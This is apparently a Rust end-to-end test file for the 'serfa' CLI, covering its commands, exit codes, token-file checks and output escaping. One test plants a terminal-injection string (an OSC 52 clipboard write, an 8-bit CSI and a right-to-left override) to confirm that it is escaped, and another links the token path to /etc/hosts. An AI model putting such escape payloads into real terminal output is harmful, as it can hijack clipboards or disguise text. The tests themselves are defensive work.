//! The command line (`docs/cli.md`), end to end: the `serfa` binary against a
//! server on a free port, with its data in a temporary folder.

use std::io::Write;
use std::os::unix::ffi::OsStrExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::sync::{Arc, Mutex};

use serde_json::{Value, json};
use serfa_core::Json;

mod bounded;

/// What starts and restarts serfa here: the systemd user unit on Linux
/// (`packaging/linux/serfa.service`), the formula's service elsewhere.
const SERVICE: &str = if cfg!(target_os = "linux") {
    "systemctl --user"
} else {
    "brew services"
};

struct Server {
    addr: String,
    db: PathBuf,
    dir: tempfile::TempDir,
    token: String,
}

/// A server whose database `fill` prepared first, through SQLite itself
/// when it must hold what the core would now refuse.
async fn start(fill: impl FnOnce(&Path, &serfa::App)) -> Server {
    start_app(fill).await.0
}

/// The same, with the app, to read what the commands stored.
async fn start_app(fill: impl FnOnce(&Path, &serfa::App)) -> (Server, serfa::App) {
    let dir = tempfile::tempdir().unwrap();
    let db = dir.path().join("serfa.db");
    let app = serfa::App::open(&db);
    fill(&db, &app);
    let token = app.token.to_string();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    let router = app.service();
    tokio::spawn(async move { axum::serve(listener, router).await.unwrap() });
    let server = Server {
        addr,
        db,
        dir,
        token,
    };
    (server, app)
}

impl Server {
    /// `cli`, with `input` on the standard input.
    async fn cli_with(&self, args: &[&str], input: &str) -> Output {
        let (addr, db) = (self.addr.clone(), self.db.display().to_string());
        let mut all = vec!["--addr".into(), addr, "--data".into(), db];
        all.extend(args.iter().map(|a| a.to_string()));
        run_with(self.dir.path(), all, Some(input)).await
    }

    /// `serfa --addr <this server> --data <its database> <args>`: an option
    /// in `args` overrides them.
    async fn cli(&self, args: &[&str]) -> Output {
        let (addr, db) = (self.addr.clone(), self.db.display().to_string());
        let mut all = vec!["--addr".into(), addr, "--data".into(), db];
        all.extend(args.iter().map(|a| a.to_string()));
        run(self.dir.path(), all).await
    }
}

/// The binary, with a throwaway home and UTC as local time.
async fn run(home: &Path, args: Vec<String>) -> Output {
    run_with(home, args, None).await
}

/// The same, `input` on its standard input (else none: not a terminal).
async fn run_with(home: &Path, args: Vec<String>, input: Option<&str>) -> Output {
    let home = home.to_owned();
    let input = input.map(String::from);
    tokio::task::spawn_blocking(move || {
        let mut child = Command::new(env!("CARGO_BIN_EXE_serfa"))
            .args(args)
            .env("HOME", home)
            .env("TZ", "UTC")
            .env_remove("SERFA_ADDR")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let mut stdin = child.stdin.take().unwrap();
        if let Some(input) = input {
            // The command may stop reading before the end: a closed pipe.
            let _ = stdin.write_all(input.as_bytes());
        }
        drop(stdin);
        bounded::output(child, bounded::LIMIT)
    })
    .await
    .unwrap()
}

fn stdout(o: &Output) -> String {
    String::from_utf8(o.stdout.clone()).unwrap()
}

fn stderr(o: &Output) -> String {
    String::from_utf8(o.stderr.clone()).unwrap()
}

fn exit(o: &Output) -> i32 {
    o.status.code().unwrap()
}

fn logo(app: &serfa::App) {
    let schema = json!({
        "title": "Logo color",
        "type": "object",
        "properties": {"color": {"enum": ["blue", "red"], "description": "The main color"}},
        "required": ["color"]
    });
    let s = &app.serfa;
    s.create_question("older", Json("{}".into())).unwrap();
    s.create_question("logo", Json(schema.to_string())).unwrap();
    let blue = Some(Json(r#"{"color":"blue"}"#.into()));
    s.add_answer("logo", blue, "fine by me".into()).unwrap();
    s.add_answer(
        "logo",
        Some(Json(r#"{"color":"pink"}"#.into())),
        String::new(),
    )
    .unwrap();
    s.set_page("logo", "<p>pick</p>").unwrap();
}

#[tokio::test]
async fn list_and_show() {
    let srv = start(|_, app| logo(app)).await;

    let o = srv.cli(&["list"]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let lines: Vec<String> = stdout(&o).lines().map(String::from).collect();
    assert_eq!(lines.len(), 3, "{lines:?}");
    assert!(lines[0].starts_with("ID ") && lines[0].ends_with("TITLE"));
    // Newest first, the answers counted, the date in local time, the title.
    assert!(lines[1].starts_with("logo ") && lines[1].ends_with("  Logo color"));
    assert!(lines[1].contains("   2  "), "{}", lines[1]);
    assert!(lines[2].starts_with("older "));
    // Which serfa, apart from the list: all of the standard error.
    assert_eq!(stderr(&o), format!("serfa on {} (from --addr)\n", srv.addr));
    assert!(!stdout(&o).contains(&srv.token), "{}", stdout(&o));

    // --json: the contract's objects, nothing around them.
    let o = srv.cli(&["--json", "list"]).await;
    assert_eq!(exit(&o), 0);
    assert_eq!(stderr(&o), "");
    let list: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(list[0]["id"], "logo");
    assert_eq!(list[0]["answers"].as_array().unwrap().len(), 2);
    assert!(list[0]["page_url"].is_string() && list[1]["page_url"].is_null());

    let o = srv.cli(&["show", "logo"]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let text = stdout(&o);
    let key = serfa::token::question_key(&srv.token, "logo");
    let page = format!("Page: http://{}/forms/logo/page?key={key}", srv.addr);
    for part in [
        "logo · Logo color · created ",
        "Questions\n  color*   one of: blue, red   The main color\n",
        "Answers (2)\n  1  ",
        "  valid\n     {\"color\": \"blue\"}\n     comment: fine by me\n  2  ",
        "  invalid: /color ",
        &page,
    ] {
        assert!(text.contains(part), "{part:?} missing from:\n{text}");
    }
    // The link opens the page.
    let link = page.strip_prefix("Page: ").unwrap();
    let res = reqwest::get(link).await.unwrap();
    assert_eq!(res.status(), 200);

    // No page, no link.
    let o = srv.cli(&["show", "older"]).await;
    assert!(!stdout(&o).contains("Page:"), "{}", stdout(&o));

    let o = srv.cli(&["show", "logo", "--json"]).await;
    let q: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(q["id"], "logo");
    assert_eq!(q["answers"][1]["valid"], false);
    assert_eq!(q["page_url"], link);
    // Without a page: null, not absent.
    let o = srv.cli(&["show", "older", "--json"]).await;
    let q: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(q.get("page_url"), Some(&Value::Null));
}

/// `list` gives the state of each form, in text and in JSON; `--pending` and
/// a prefix keep the forms they name, in both.
#[tokio::test]
async fn list_gives_and_filters_the_states() {
    let srv = start(|_, app| {
        let s = &app.serfa;
        for id in ["web-old", "web-done", "web-wrong", "web-new", "api-new"] {
            s.create_question(id, Json(r#"{"type": "integer"}"#.into()))
                .unwrap();
        }
        let answer = |id, value: &str| {
            s.add_answer(id, Some(Json(value.into())), String::new())
                .unwrap()
        };
        answer("web-old", "1");
        answer("web-done", "\"x\"");
        answer("web-done", "1");
        answer("web-wrong", "\"x\"");
    })
    .await;
    assert_eq!(exit(&srv.cli(&["close", "web-old"]).await), 0);

    // Newest first, as without a filter.
    let (api, new) = (("api-new", "pending"), ("web-new", "pending"));
    let (wrong, done) = (("web-wrong", "pending"), ("web-done", "answered"));
    let old = ("web-old", "closed");
    for (args, expected) in [
        (&[][..], &[api, new, wrong, done, old][..]),
        (&["--pending"], &[api, new, wrong]),
        (&["web-"], &[new, wrong, done, old]),
        (&["web-", "--pending"], &[new, wrong]),
        (&["none"], &[]),
    ] {
        let args = [&["list"], args].concat();
        let o = srv.cli(&args).await;
        assert_eq!(exit(&o), 0, "{args:?}: {}", stderr(&o));
        let text = stdout(&o);
        assert!(text.starts_with("ID ") && text.contains("   STATE     ANSWERS  "));
        let rows: Vec<(&str, &str)> = text
            .lines()
            .skip(1)
            .map(|l| {
                let mut words = l.split_whitespace();
                (words.next().unwrap(), words.next().unwrap())
            })
            .collect();
        assert_eq!(rows, expected, "{args:?}");

        let o = srv.cli(&[&args[..], &["--json"]].concat()).await;
        let forms: Vec<Value> = serde_json::from_str(&stdout(&o)).unwrap();
        let states: Vec<(&str, &str)> = forms
            .iter()
            .map(|f| (f["id"].as_str().unwrap(), f["state"].as_str().unwrap()))
            .collect();
        assert_eq!(states, expected, "{args:?}");
        // The rest is the object of the server.
        assert!(forms.iter().all(|f| f["schema"]["type"] == "integer"));
    }
    assert_eq!(exit(&srv.cli(&["list", "web-", "api-"]).await), 2);
}

#[tokio::test]
async fn exit_codes() {
    let srv = start(|_, app| logo(app)).await;

    // Unknown id: 3, with the contract's error in --json.
    let o = srv.cli(&["show", "nope"]).await;
    assert_eq!(exit(&o), 3);
    assert!(
        stderr(&o).starts_with("serfa: form not found"),
        "{}",
        stderr(&o)
    );
    let o = srv.cli(&["show", "nope", "--json"]).await;
    assert_eq!(exit(&o), 3);
    let e: Value = serde_json::from_str(&stderr(&o)).unwrap();
    assert_eq!(e["error"]["code"], "form_not_found");
    assert!(e["error"]["request_id"].is_string());
    assert!(o.stdout.is_empty());

    // Usage: 2, before anything is sent.
    let home = srv.dir.path();
    for args in [vec!["nope"], vec!["show"], vec!["list", "--nope"]] {
        let o = run(home, args.iter().map(|a| a.to_string()).collect()).await;
        assert_eq!(exit(&o), 2, "{args:?}");
    }
    for addr in [
        "192.0.2.1:7777",
        "127.0.0.1:80@example.com",
        "127.0.0.1:99999",
        "127.0.0.1:000047811",
    ] {
        let o = srv.cli(&["list", "--addr", addr]).await;
        assert_eq!(exit(&o), 2, "{addr}: {}", stderr(&o));
        let why = if addr == "127.0.0.1:99999" || addr == "127.0.0.1:000047811" {
            "the port must be 1 to 65535"
        } else {
            "not a loopback address"
        };
        assert!(stderr(&o).contains(why), "{addr}: {}", stderr(&o));
    }
    let o = srv
        .cli(&["list", "--addr", "192.0.2.1:7777", "--json"])
        .await;
    let e: Value = serde_json::from_str(&stderr(&o)).unwrap();
    assert_eq!(e["error"]["code"], "usage");

    // Nobody listens: 6.
    let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = free.local_addr().unwrap().to_string();
    drop(free);
    let o = srv.cli(&["list", "--addr", &addr]).await;
    assert_eq!(exit(&o), 6);
    let expected = format!(
        "serfa: server_unreachable: serfa does not answer on {addr}: start it with {SERVICE} start serfa\n"
    );
    assert_eq!(stderr(&o), expected);

    // The token: missing, owned by another account, open to others, refused.
    let other = tempfile::tempdir().unwrap();
    let data = other.path().join("serfa.db").display().to_string();
    let token = other.path().join("token");
    let cli = |data: String| {
        let addr = srv.addr.clone();
        run(
            home,
            vec!["list".into(), "--addr".into(), addr, "--data".into(), data],
        )
    };
    let o = cli(data.clone()).await;
    assert_eq!(exit(&o), 7, "{}", stderr(&o));
    assert!(stderr(&o).contains("no token at"));
    // A link is refused, even to this account's own token: whoever owns
    // the folder could swap it between a check and a read.
    for target in [Path::new("/etc/hosts"), &srv.dir.path().join("token")] {
        std::os::unix::fs::symlink(target, &token).unwrap();
        let o = cli(data.clone()).await;
        assert_eq!(exit(&o), 7);
        assert!(stderr(&o).contains("is a symbolic link"), "{}", stderr(&o));
        std::fs::remove_file(&token).unwrap();
    }
    // Anything but a file, or too long to be a token.
    std::fs::create_dir(&token).unwrap();
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&token, std::fs::Permissions::from_mode(0o700)).unwrap();
    assert_eq!(exit(&cli(data.clone()).await), 7);
    std::fs::remove_dir(&token).unwrap();
    std::fs::write(&token, "0".repeat(1 << 20)).unwrap();
    std::fs::set_permissions(&token, std::fs::Permissions::from_mode(0o600)).unwrap();
    let o = cli(data.clone()).await;
    assert_eq!(exit(&o), 7);
    assert!(stderr(&o).contains("not a serfa token"), "{}", stderr(&o));
    // A token, then more than 1 KiB of blanks: past 1 KiB, not a token.
    std::fs::write(&token, format!("{}{}", "0".repeat(64), " ".repeat(2048))).unwrap();
    let o = cli(data.clone()).await;
    assert_eq!(exit(&o), 7);
    assert!(stderr(&o).contains("not a serfa token"), "{}", stderr(&o));
    std::fs::remove_file(&token).unwrap();
    std::fs::write(&token, format!("{}\n", "0".repeat(64))).unwrap();
    std::fs::set_permissions(&token, std::fs::Permissions::from_mode(0o644)).unwrap();
    let o = cli(data.clone()).await;
    assert_eq!(exit(&o), 7);
    assert!(
        stderr(&o).contains("open to other accounts"),
        "{}",
        stderr(&o)
    );
    // A well-formed token the server does not know: it cannot prove it
    // holds it, and the token is not sent.
    std::fs::set_permissions(&token, std::fs::Permissions::from_mode(0o600)).unwrap();
    let o = cli(data).await;
    assert_eq!(exit(&o), 7);
    assert!(
        stderr(&o).starts_with("serfa: the server on") && stderr(&o).contains("did not prove"),
        "{}",
        stderr(&o)
    );
    let remedy = format!("is older than this command ({SERVICE} restart serfa)\n");
    assert!(stderr(&o).ends_with(&remedy), "{}", stderr(&o));
}

/// `\x1b]52;…` writes the clipboard, `\x9b` is an 8-bit CSI, U+202E turns
/// the text around: none reaches the terminal, in text or in JSON.
#[tokio::test]
async fn untrusted_content_is_escaped() {
    const NASTY: &str = "x\x1b]52;c;aGk=\x07\u{9b}31m\u{202e}y";
    let srv = start(|db, _| {
        // The core refuses such an id now; an older base may hold one.
        let conn = rusqlite::Connection::open(db).unwrap();
        let schema = json!({"title": NASTY, "type": "object", "properties": {}}).to_string();
        conn.execute(
            "INSERT INTO questions (id, schema, created_at) VALUES (?1, ?2, '2026-11-04T10:00:00Z')",
            [NASTY, &schema],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO answers (question_id, comment, created_at) VALUES (?1, ?1, '2026-11-04T10:01:00Z')",
            [NASTY],
        )
        .unwrap();
    })
    .await;
    let raw = |s: &str| s.contains('\x1b') || s.contains('\u{9b}') || s.contains('\u{202e}');
    let shown = r"x\u{1b}]52;c;aGk=\u{7}\u{9b}31m\u{202e}y";

    let o = srv.cli(&["list"]).await;
    let text = stdout(&o);
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert!(!raw(&text), "{text:?}");
    assert_eq!(text.matches(shown).count(), 2, "id and title: {text}");

    let o = srv.cli(&["show", NASTY]).await;
    let text = stdout(&o);
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert!(!raw(&text), "{text:?}");
    assert_eq!(text.matches(shown).count(), 3, "id, title, comment: {text}");

    for args in [vec!["list", "--json"], vec!["show", NASTY, "--json"]] {
        let o = srv.cli(&args).await;
        let text = stdout(&o);
        assert!(!raw(&text), "{text:?}");
        assert!(
            text.contains(r"\u001b]52;") && text.contains(r"\u009b") && text.contains(r"\u202e")
        );
        // The value does not change, only its bytes.
        let v: Value = serde_json::from_str(&text).unwrap();
        let q = if v.is_array() { &v[0] } else { &v };
        assert_eq!(q["id"], NASTY);
        assert_eq!(q["answers"][0]["comment"], NASTY);
    }
}

/// `serfa` alone prints the help, and starts nothing. Without HOME: a binary
/// that still ran the server would stop there, before the default address,
/// where a person's own Serfa may listen.
#[test]
fn serfa_alone_prints_the_help() {
    for args in [&[][..], &["help"]] {
        let child = Command::new(env!("CARGO_BIN_EXE_serfa"))
            .args(args)
            .env_remove("HOME")
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let o = bounded::output(child, bounded::LIMIT);
        assert_eq!(exit(&o), 0, "{args:?}: {}", stderr(&o));
        assert_eq!(stdout(&o), format!("{}\n", serfa::cli::USAGE));
        assert_eq!(stderr(&o), "");
    }
}

/// `serfa | head -n 1`: the help follows the rule of every command.
#[test]
fn the_help_into_a_closed_pipe_ends_quietly() {
    let mut child = Command::new(env!("CARGO_BIN_EXE_serfa"))
        .env_remove("HOME")
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    // The only reader of the pipe: every write fails with EPIPE.
    drop(child.stdout.take());
    let o = bounded::output(child, bounded::LIMIT);
    assert_eq!((exit(&o), stderr(&o)), (0, String::new()));
}

/// `serfa serve` runs the server.
#[tokio::test]
async fn serve_runs_the_server() {
    let dir = tempfile::tempdir().unwrap();
    let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = free.local_addr().unwrap().to_string();
    drop(free);
    // Its output to nowhere, and killed even if the test panics.
    let server = KillOnDrop(
        Command::new(env!("CARGO_BIN_EXE_serfa"))
            .args(["serve", "--addr", &addr, "-data"])
            .arg(dir.path().join("serfa.db"))
            .env("HOME", dir.path())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap(),
    );
    let mut up = false;
    for _ in 0..100 {
        if let Ok(res) = reqwest::get(format!("http://{addr}/")).await {
            up = res.status() == 200;
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    drop(server);
    assert!(up, "serve did not serve");
    assert!(dir.path().join("token").exists());
}

#[tokio::test]
async fn answer() {
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let stored = |n: usize| app.serfa.get("logo").unwrap().answers[n].clone();

    // In argument, the bytes as written; the stored answer comes back.
    let o = srv
        .cli(&["answer", "logo", r#"{"color":  "red"}"#, "--comment", "ok"])
        .await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert!(o.stderr.is_empty(), "{}", stderr(&o));
    let text = stdout(&o);
    assert!(
        text.contains("  valid\n  {\"color\": \"red\"}\n  comment: ok"),
        "{text}"
    );
    assert_eq!(stored(2).answer.unwrap().0, r#"{"color":  "red"}"#);
    assert_eq!(stored(2).comment, "ok");

    // On the standard input, with --json: the stored answer of the contract.
    let o = srv
        .cli_with(
            &["answer", "logo", "-", "--json"],
            "{\"color\": \"blue\"}\n",
        )
        .await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let a: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(a["answer"], json!({"color": "blue"}));
    assert_eq!(a["valid"], true);
    assert_eq!(stored(3).answer.unwrap().0, r#"{"color": "blue"}"#);

    // A comment alone.
    let o = srv.cli(&["answer", "logo", "--comment", "no idea"]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert!(stored(4).answer.is_none());
    assert_eq!(stored(4).comment, "no idea");

    // Kept with valid: false: 0, so that no script sends it again; the
    // errors on the standard error.
    let o = srv.cli(&["answer", "logo", r#"{"color": "pink"}"#]).await;
    assert_eq!(exit(&o), 0);
    assert!(stdout(&o).contains("invalid: /color"), "{}", stdout(&o));
    let warning = stderr(&o);
    assert!(
        warning.starts_with("warning: answer stored with valid: false\n  /color: "),
        "{warning}"
    );
    assert!(!stored(5).valid);
    let o = srv.cli(&["answer", "logo", "-7", "--json"]).await;
    assert_eq!(exit(&o), 0);
    assert!(
        o.stderr.is_empty(),
        "--json keeps the standard error for errors"
    );
    assert_eq!(app.serfa.get("logo").unwrap().answers.len(), 7);

    // Unreadable JSON: 4, nothing sent; unknown question: 3; nothing to
    // send off a terminal: 2.
    for (args, code) in [
        (vec!["answer", "logo", "{color: red}"], 4),
        (vec!["answer", "logo", "1, \"comment\": \"x\""], 4),
        (vec!["answer", "nope", "{}"], 3),
        (vec!["answer", "logo"], 2),
    ] {
        let o = srv.cli(&args).await;
        assert_eq!(exit(&o), code, "{args:?}: {}", stderr(&o));
    }
    let o = srv.cli_with(&["answer", "logo", "-"], "nope").await;
    assert_eq!(exit(&o), 4);
    // Past what the server takes: 4, read no further, nothing sent.
    let huge = format!("\"{}\"", "x".repeat(3 << 20));
    let o = srv.cli_with(&["answer", "logo", "-"], &huge).await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert!(stderr(&o).contains("larger than"), "{}", stderr(&o));
    // As written: blanks JSON does not know are not blanks.
    let o = srv.cli(&["answer", "logo", "\u{a0}1\u{a0}"]).await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert_eq!(app.serfa.get("logo").unwrap().answers.len(), 7);
    // An argument that is not UTF-8: 4, no panic.
    let not_utf8 = std::ffi::OsStr::from_bytes(b"\"\xff\"").to_owned();
    let (addr, db, home) = (srv.addr.clone(), srv.db.clone(), srv.dir.path().to_owned());
    let o = tokio::task::spawn_blocking(move || {
        let child = Command::new(env!("CARGO_BIN_EXE_serfa"))
            .args(["answer", "logo"])
            .arg(not_utf8)
            .args(["--addr", &addr, "--data"])
            .arg(db)
            .env("HOME", home)
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        bounded::output(child, bounded::LIMIT)
    })
    .await
    .unwrap();
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert!(stderr(&o).contains("not UTF-8"), "{}", stderr(&o));
    assert_eq!(app.serfa.get("logo").unwrap().answers.len(), 7);

    // The connection drops once the answer is sent: it may be stored, 6,
    // and no second try.
    let cut = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = cut.local_addr().unwrap().to_string();
    let token = srv.token.clone();
    let (sent, hangup) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        prove(&cut, &token);
        let mut tries = 0;
        for stream in cut.incoming().take(1) {
            let mut stream = stream.unwrap();
            std::io::Read::read(&mut stream, &mut [0; 4096]).unwrap();
            tries += 1;
        }
        cut.set_nonblocking(true).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(300));
        sent.send(tries + cut.incoming().take_while(Result::is_ok).count())
    });
    let o = srv.cli(&["answer", "logo", "{}", "--addr", &addr]).await;
    assert_eq!(exit(&o), 6);
    assert!(
        stderr(&o)
            .ends_with("broke: the answer may have been stored: check with serfa show logo\n"),
        "{}",
        stderr(&o)
    );
    let tries = hangup.recv_timeout(std::time::Duration::from_secs(10));
    assert_eq!(tries.unwrap(), 1, "sent once");
}

#[tokio::test]
async fn ask() {
    let (srv, app) = start_app(|_, _| {}).await;
    let dir = srv.dir.path();
    let schema = dir.join("schema.json");
    std::fs::write(
        &schema,
        r#"{"title": "Pick", "type": "object", "properties": {"b": {}, "a": {}}}"#,
    )
    .unwrap();
    let page = dir.join("page.html");
    std::fs::write(&page, "<p>pick</p>").unwrap();
    let (schema, page) = (schema.display().to_string(), page.display().to_string());

    // The question, then its page: the link of PUT …/page.
    let o = srv
        .cli(&["ask", "pick", "--schema", &schema, "--page", &page])
        .await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let key = serfa::token::question_key(&srv.token, "pick");
    let link = format!("http://{}/forms/pick/page?key={key}", srv.addr);
    assert_eq!(stdout(&o), format!("created pick\npage: {link}\n"));
    assert_eq!(app.serfa.page("pick").unwrap(), "<p>pick</p>");
    let stored = app.serfa.get("pick").unwrap().schema.0;
    assert!(stored.find("\"b\"") < stored.find("\"a\""), "{stored}");

    // The schema on the standard input; --json: the question created.
    let o = srv
        .cli_with(
            &["ask", "piped", "--schema", "-", "--json"],
            r#"{"type": "string"}"#,
        )
        .await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let q: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(q["id"], "piped");
    assert_eq!(q["schema"], json!({"type": "string"}));
    assert!(q.get("page_url").is_none());
    let o = srv
        .cli_with(
            &["ask", "paged", "--schema", "-", "--page", &page, "--json"],
            "{}",
        )
        .await;
    let q: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert!(
        q["page_url"]
            .as_str()
            .unwrap()
            .ends_with(&serfa::token::question_key(&srv.token, "paged"))
    );

    // Id taken: 5; schema refused or unreadable: 4; id refused: 4; a file
    // that cannot be read: 2, before anything is created.
    let missing = dir.join("missing.html").display().to_string();
    for (args, input, code) in [
        (vec!["ask", "pick", "--schema", "-"], "{}", 5),
        (vec!["ask", "bad", "--schema", "-"], r#"{"type": 42}"#, 4),
        (vec!["ask", "bad", "--schema", "-"], "{type: string}", 4),
        (vec!["ask", "a/b", "--schema", "-"], "{}", 4),
        (
            vec!["ask", "bad", "--schema", "-", "--page", &missing],
            "{}",
            2,
        ),
    ] {
        let o = srv.cli_with(&args, input).await;
        assert_eq!(exit(&o), code, "{args:?} {input}: {}", stderr(&o));
    }
    assert!(app.serfa.get("bad").is_err(), "nothing created");
    // A schema just under 1 MiB, the id around it past the server's limit
    // on the whole body: refused before anything is sent.
    let near = dir.join("near.json");
    let fill = (1 << 20) - r#"{"description":""}"#.len() - 4;
    std::fs::write(
        &near,
        format!(r#"{{"description":"{}"}}"#, "x".repeat(fill)),
    )
    .unwrap();
    let near = near.display().to_string();
    let o = srv.cli(&["ask", "big", "--schema", &near]).await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert!(
        stderr(&o).contains("schema and id together"),
        "{}",
        stderr(&o)
    );
    // Not a file, or blanks JSON does not know around the schema.
    let o = srv.cli(&["ask", "bad", "--schema", "/dev/zero"]).await;
    assert_eq!(exit(&o), 2, "{}", stderr(&o));
    let o = srv
        .cli_with(&["ask", "bad", "--schema", "-"], "\u{a0}{}\u{a0}")
        .await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert!(app.serfa.get("bad").is_err(), "nothing created");

    // A page the server would refuse is refused before the question is
    // created: a script that runs ask again gets no form_exists.
    let empty = dir.join("empty.html");
    std::fs::write(&empty, "").unwrap();
    let empty = empty.display().to_string();
    let o = srv
        .cli_with(&["ask", "halfway", "--schema", "-", "--page", &empty], "{}")
        .await;
    assert_eq!(exit(&o), 4, "{}", stderr(&o));
    assert_eq!(stdout(&o), "");
    assert!(
        stderr(&o).ends_with("empty.html is empty\n"),
        "{}",
        stderr(&o)
    );
    assert!(app.serfa.get("halfway").is_err(), "nothing created");
}

/// `upload` puts a file as the page of a question, the first one or the
/// next, and prints its link: a closed question takes one too, and stays
/// closed.
#[tokio::test]
async fn upload() {
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let file = |name: &str, html: &[u8]| {
        let path = srv.dir.path().join(name);
        std::fs::write(&path, html).unwrap();
        path.display().to_string()
    };
    let (one, two) = (file("1.html", b"<p>one</p>"), file("2.html", b"<p>two</p>"));
    let link = |id: &str| {
        let key = serfa::token::question_key(&srv.token, id);
        format!("http://{}/forms/{id}/page?key={key}", srv.addr)
    };

    let o = srv.cli(&["upload", "logo", &one]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert_eq!(stdout(&o), link("logo") + "\n");
    assert_eq!(app.serfa.page("logo").unwrap(), "<p>one</p>");
    let o = srv.cli(&["upload", "logo", &two, "--json"]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    let body: Value = serde_json::from_str(&stdout(&o)).unwrap();
    assert_eq!(body, json!({"url": link("logo")}));
    assert_eq!(app.serfa.page("logo").unwrap(), "<p>two</p>");
    assert_eq!(app.serfa.get("logo").unwrap().answers.len(), 2);

    // Refused: what the file holds (4), or a file that cannot be read (2).
    // The page stays.
    let big = "x".repeat(serfa_core::MAX_PAGE_BYTES + 1);
    let missing = srv.dir.path().join("none.html").display().to_string();
    for (page, code, why) in [
        (file("empty.html", b""), 4, "empty.html is empty"),
        (file("blank.html", b"<!-- <p>x</p>"), 4, "shows nothing"),
        (file("big.html", big.as_bytes()), 4, "is larger than"),
        (file("latin1.html", b"caf\xe9"), 4, "not UTF-8"),
        (missing, 2, "cannot read"),
    ] {
        let o = srv.cli(&["upload", "logo", &page]).await;
        assert_eq!(exit(&o), code, "{page}: {}", stderr(&o));
        assert!(stderr(&o).contains(why), "{page}: {}", stderr(&o));
        assert_eq!(stdout(&o), "", "{page}");
        assert_eq!(app.serfa.page("logo").unwrap(), "<p>two</p>", "{page}");
    }

    // An unknown question: 3, and none is created.
    let o = srv.cli(&["upload", "nope", &one, "--json"]).await;
    assert_eq!(exit(&o), 3, "{}", stderr(&o));
    let e: Value = serde_json::from_str(&stderr(&o)).unwrap();
    assert_eq!(e["error"]["code"], "form_not_found");
    assert_eq!(stdout(&o), "");
    assert!(app.serfa.get("nope").is_err());

    // A closed question takes its page, and stays closed.
    assert_eq!(exit(&srv.cli(&["close", "older"]).await), 0);
    let o = srv.cli(&["upload", "older", &one]).await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert_eq!(stdout(&o), link("older") + "\n");
    assert_eq!(app.serfa.page("older").unwrap(), "<p>one</p>");
    assert!(app.serfa.get("older").unwrap().closure.is_some());
}

/// A page whose script calls the addresses of before contract v7 goes
/// through, as it is, with a warning: `upload` and `ask --page` alike. The
/// address of another site and the example pages give none.
#[tokio::test]
async fn a_page_with_the_old_addresses_is_sent_with_a_warning() {
    let (srv, app) = start_app(|_, app| logo(app)).await;
    let path = srv.dir.path().join("page.html").display().to_string();
    let warning = format!(
        "warning: {path}: its script calls /questions/…, which is /forms/… since contract v7: correct it and send the page again\n"
    );
    let text = "<p>x</p><script>fetch(`/questions/${id}/answers`)</script>";
    let regex = r"<p>x</p><script>location.pathname.match(/^\/questions\/(.+)\/page$/)</script>";
    for html in [text, regex] {
        std::fs::write(&path, html).unwrap();
        for json in [false, true] {
            let mut args = vec!["upload", "logo", &path];
            args.extend(json.then_some("--json"));
            let o = srv.cli(&args).await;
            assert_eq!(exit(&o), 0, "{}", stderr(&o));
            assert_eq!(stderr(&o), warning, "{html}");
            assert!(stdout(&o).contains("/forms/logo/page?key="), "{html}");
            assert_eq!(app.serfa.page("logo").unwrap(), html);
        }
    }
    let ask = ["ask", "asked", "--schema", "-", "--page", &path];
    let o = srv.cli_with(&ask, "{}").await;
    assert_eq!(exit(&o), 0, "{}", stderr(&o));
    assert_eq!(stderr(&o), warning);
    assert_eq!(app.serfa.page("asked").unwrap(), regex);

    let skill = concat!(env!("CARGO_MANIFEST_DIR"), "/../skills/serfa");
    let example = |name: &str| std::fs::read_to_string(format!("{skill}/{name}")).unwrap();
    for html in [
        r#"<p>x</p><script>open("https://stackoverflow.com/questions/1")</script>"#.to_owned(),
        r"<p>x</p><script>/^https:\/\/a\.b\/questions\/2/</script>".to_owned(),
        "<p>GET /questions/{id}</p>".to_owned(),
        example("page.html"),
        example("briefing.html"),
    ] {
        std::fs::write(&path, &html).unwrap();
        let o = srv.cli(&["upload", "logo", &path]).await;
        assert_eq!(exit(&o), 0, "{}", stderr(&o));
